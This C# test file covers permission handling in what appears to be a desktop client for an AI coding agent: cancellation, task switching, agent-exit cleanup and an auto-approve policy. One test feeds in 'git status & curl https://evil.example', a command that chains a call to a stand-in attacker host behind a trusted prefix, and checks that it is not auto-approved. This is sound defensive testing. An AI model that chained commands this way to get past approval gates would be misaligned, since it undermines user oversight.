using System.Text.Json;
using ZCode.Domain.Json;
using ZCode.Domain.Models;
using ZCode.Services;
using ZCode.Services.ClientPlugins;
using ZCode.Services.Mock;
using ZCode.Tests.Support;
using ZCode.ViewModels.Interaction;
using ZCode.ViewModels.Shell;
using Xunit;

namespace ZCode.Tests;

/// <summary>
/// Adversarial hardening batch A — core compose-root coverage that needs the mock host stack:
/// interaction cancellation, rapid A → B → A task switching, agent-exit cleanup, and the
/// single-<c>&amp;</c> auto-approve bypass at the decision-gate boundary.
/// </summary>
public sealed class HardeningBatchACoreTests
{
    // ── 1. Single `&` chaining bypass ───────────────────────────────────────────────────────

    [Fact]
    public void Single_ampersand_never_auto_approves_a_trusted_prefix()
    {
        var cfg = AutonomousDecisionConfig.Default;
        var chained = DeterministicPermissionPolicy.Evaluate(
            MakeBashRequest("git status & curl https://evil.example"), cfg);
        Assert.NotEqual(DeterministicDecisionKind.SafeAutoApprove, chained.Kind);
        Assert.Equal(DeterministicDecisionKind.RequireUserConfirmation, chained.Kind);

        var plain = DeterministicPermissionPolicy.Evaluate(MakeBashRequest("git status"), cfg);
        Assert.Equal(DeterministicDecisionKind.SafeAutoApprove, plain.Kind);
    }

    private static PermissionRequest MakeBashRequest(string command) =>
        new(
            InteractionId: "req",
            RequestId: "req",
            Kind: PermissionKind.Permission,
            SessionId: "sess_1",
            ToolName: "run_command",
            RiskLevel: "medium",
            Question: $"Run `{command}`?",
            Options: [new PermissionOption("allow_once", "允许本次", "allow_once")],
            ExpiresAt: null,
            RawPayloadJson: JsonSerializer.Serialize(new Dictionary<string, string> { ["command"] = command },
                ZCodeJson.Info<Dictionary<string, string>>()));

    // ── 4. InteractionCoordinator cancellation ─────────────────────────────────────────────

    [Fact]
    public async Task Coordinator_cancel_all_releases_the_active_prompt()
    {
        var interactions = new FakeInteractionService();
        var coordinator = new InteractionCoordinator(interactions, new BlockingPresenter(),
            InlineUiDispatcher.Instance);

        interactions.Raise(Permission("req-cancel", "sess_1"));
        await WaitUntilAsync(() => coordinator.ActiveRequest is not null);

        coordinator.CancelAll("agent-exited");

        // Cancelling resolves the active decision as "dismissed" so PumpAsync resumes (no deadlock).
        await WaitUntilAsync(() => coordinator.ActiveRequest is null);
        await WaitUntilAsync(() => interactions.Cancelled.Contains("req-cancel"));
        Assert.True(coordinator.QueuedCount == 0);
    }

    [Fact]
    public async Task Coordinator_does_not_reach_the_agent_after_dispose()
    {
        var interactions = new FakeInteractionService();
        var coordinator = new InteractionCoordinator(interactions, new BlockingPresenter(),
            InlineUiDispatcher.Instance);
        interactions.Raise(Permission("req-dispose", "sess_1"));
        await WaitUntilAsync(() => coordinator.ActiveRequest is not null);

        coordinator.Dispose();
        await WaitUntilAsync(() => coordinator.ActiveRequest is null);

        // After disposal the prompt is released and no late host call is attempted by the loop.
        Assert.True(interactions.Cancelled.Count <= 1);
    }

    // ── 10. Rapid A → B → A task switching keeps A active ──────────────────────────────────

    [Fact]
    public async Task Rapid_A_B_A_clicks_keep_A_active()
    {
        await using var stack = await MockStack.CreateAsync(new MockHostOptions { Realtime = false });
        using var main = new MainViewModel(
            new CoreHostServices(stack.Host, stack.Projects, stack.Tasks, stack.Sessions,
                stack.Interactions, stack.AuthModels),
            new FakePresenter());
        await main.InitializeCommand.ExecuteAsync(null);

        var project = main.Projects.SelectedProject!;
        var a = new TaskItemViewModel(new TaskItem("sess_A", project.Id, "A", "idle", null,
            DateTimeOffset.UtcNow, false, false));
        var b = new TaskItemViewModel(new TaskItem("sess_B", project.Id, "B", "idle", null,
            DateTimeOffset.UtcNow, false, false));

        // Fire A → B → A without awaiting: the final A click must invalidate B's in-flight open.
        var openA = main.OpenTaskAsync(a);
        _ = main.OpenTaskAsync(b);
        await main.OpenTaskAsync(a);
        await openA;

        // Let any straggler continuations settle, then assert the final visible session is A.
        await Task.Delay(150);
        Assert.Equal("sess_A", main.Session.SessionId);
    }

    // ── 10b. Agent exit stops streaming & clears the inline approval ───────────────────────

    [Fact]
    public async Task Agent_exit_stops_streaming_and_clears_the_pending_approval()
    {
        await using var stack = await MockStack.CreateAsync(new MockHostOptions { Realtime = false });
        using var main = new MainViewModel(
            new CoreHostServices(stack.Host, stack.Projects, stack.Tasks, stack.Sessions,
                stack.Interactions, stack.AuthModels),
            new FakePresenter());
        await main.InitializeCommand.ExecuteAsync(null);

        typeof(ZCode.ViewModels.Session.SessionViewModel)
            .GetProperty(nameof(ZCode.ViewModels.Session.SessionViewModel.IsStreaming))!
            .SetValue(main.Session, true);
        var request = new PermissionRequest("req-exit", "req-exit", PermissionKind.Permission,
            main.Session.SessionId ?? "sess_1", "shell", "medium", "?", [], null);
        typeof(MainViewModel).GetProperty(nameof(MainViewModel.PendingApproval))!
            .SetValue(main, PendingApprovalViewModel.From(request));
        Assert.True(main.Session.IsStreaming);
        Assert.NotNull(main.PendingApproval);

        typeof(MainViewModel)
            .GetMethod("ApplyAgentStatus",
                System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic)!
            .Invoke(main, [new AgentStatus(AgentState.Exited, null, 0, 0, null)]);

        Assert.False(main.Session.IsStreaming);
        Assert.Null(main.PendingApproval);
    }

    // ── Helpers ────────────────────────────────────────────────────────────────────────────

    private static PermissionRequest Permission(string id, string sessionId) =>
        new(id, id, PermissionKind.Permission, sessionId, "shell", "medium", "?", 
            [new PermissionOption("allow_once", "允许", "allow_once")], null);

    private static async Task WaitUntilAsync(Func<bool> condition)
    {
        var deadline = DateTime.UtcNow + TimeSpan.FromSeconds(5);
        while (DateTime.UtcNow < deadline)
        {
            if (condition()) return;
            await Task.Delay(20);
        }

        Assert.True(condition(), "condition timed out");
    }

    private sealed class FakeInteractionService : IInteractionService
    {
        public event Action<PermissionRequest>? Requested;

        public event Action<InteractionResolution>? Resolved
        {
            add { }
            remove { }
        }

        public List<string> Cancelled { get; } = [];

        public void Raise(PermissionRequest request) => Requested?.Invoke(request);

        public Task ResolveAsync(InteractionDecision decision, CancellationToken ct = default) =>
            Task.CompletedTask;

        public Task CancelAsync(string interactionId, string? reason = null, CancellationToken ct = default)
        {
            lock (Cancelled) Cancelled.Add(interactionId);
            return Task.CompletedTask;
        }
    }

    /// <summary>A permission window that never answers on its own, like a modal left open by a crash.</summary>
    private sealed class BlockingPresenter : IInteractionPresenter, IClosableInteractionPresenter
    {
        private readonly TaskCompletionSource<InteractionDecision?> _gate =
            new(TaskCreationOptions.RunContinuationsAsynchronously);

        public Task<InteractionDecision?> ShowPermissionAsync(PermissionDialogViewModel viewModel,
            CancellationToken ct = default) => _gate.Task;

        public Task<InteractionDecision?> ShowAskUserAsync(AskUserViewModel viewModel,
            CancellationToken ct = default) => _gate.Task;

        public Task<string?> ShowRenameAsync(string currentTitle, CancellationToken ct = default) =>
            Task.FromResult<string?>(null);

        public Task<string?> ShowSearchAsync(string initialQuery, CancellationToken ct = default) =>
            Task.FromResult<string?>(null);

        public Task<bool> ConfirmOpenWorkspaceAsync(string path, CancellationToken ct = default) =>
            Task.FromResult(false);

        public Task ShowMessageAsync(string title, string message, CancellationToken ct = default) =>
            Task.CompletedTask;

        public void ClosePending() { }
    }
}
